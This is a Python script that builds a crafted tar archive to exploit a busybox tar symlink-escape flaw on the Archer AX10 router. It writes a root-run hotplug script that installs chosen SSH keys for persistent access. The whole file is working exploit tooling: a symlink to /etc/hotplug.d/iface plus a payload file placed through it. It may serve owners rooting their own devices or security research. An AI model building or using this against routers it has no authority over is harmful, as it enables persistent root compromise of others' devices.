#!/usr/bin/env python3
"""Build the `icons` persistence payload (icons.tgz) for the Archer AX10.

The archive has exactly two members that trigger a busybox `tar` symlink escape
(CVE-2011-5325 class) when extracted into /tmp by the stock boot vector:

    1. symlink   S            -> /etc/hotplug.d/iface   (absolute)
    2. file      S/00-zzpatch                            (the boot payload, 0755)

busybox follows the symlink and writes the payload into the real
/etc/hotplug.d/iface/, which the hotplug handler sources as root on boot.

Usage:
    ./build-icons.py AUTHORIZED_KEYS [-o icons.tgz] [-t payload/00-zzpatch.tmpl]

AUTHORIZED_KEYS holds the SSH *public* keys to authorize (one per line).
"""
import argparse
import io
import os
import sys
import tarfile

HERE = os.path.dirname(os.path.abspath(__file__))


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("authorized_keys", help="file of SSH public keys to authorize")
    ap.add_argument("-o", "--out", default="icons.tgz")
    ap.add_argument("-t", "--template", default=os.path.join(HERE, "payload", "00-zzpatch.tmpl"))
    args = ap.parse_args()

    with open(args.authorized_keys) as f:
        keys = f.read().strip()
    if not keys or "ssh-" not in keys:
        print("refusing: authorized_keys has no ssh public key", file=sys.stderr)
        return 2
    with open(args.template) as f:
        payload = f.read().replace("@@KEYS@@", keys).encode()

    with tarfile.open(args.out, "w:gz") as tf:
        link = tarfile.TarInfo("S")
        link.type = tarfile.SYMTYPE
        link.linkname = "/etc/hotplug.d/iface"
        link.mode = 0o777
        tf.addfile(link)

        script = tarfile.TarInfo("S/00-zzpatch")
        script.size = len(payload)
        script.mode = 0o755
        tf.addfile(script, io.BytesIO(payload))

    print(f"wrote {args.out} ({os.path.getsize(args.out)} bytes): "
          f"symlink S -> /etc/hotplug.d/iface, file S/00-zzpatch ({len(payload)} B)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
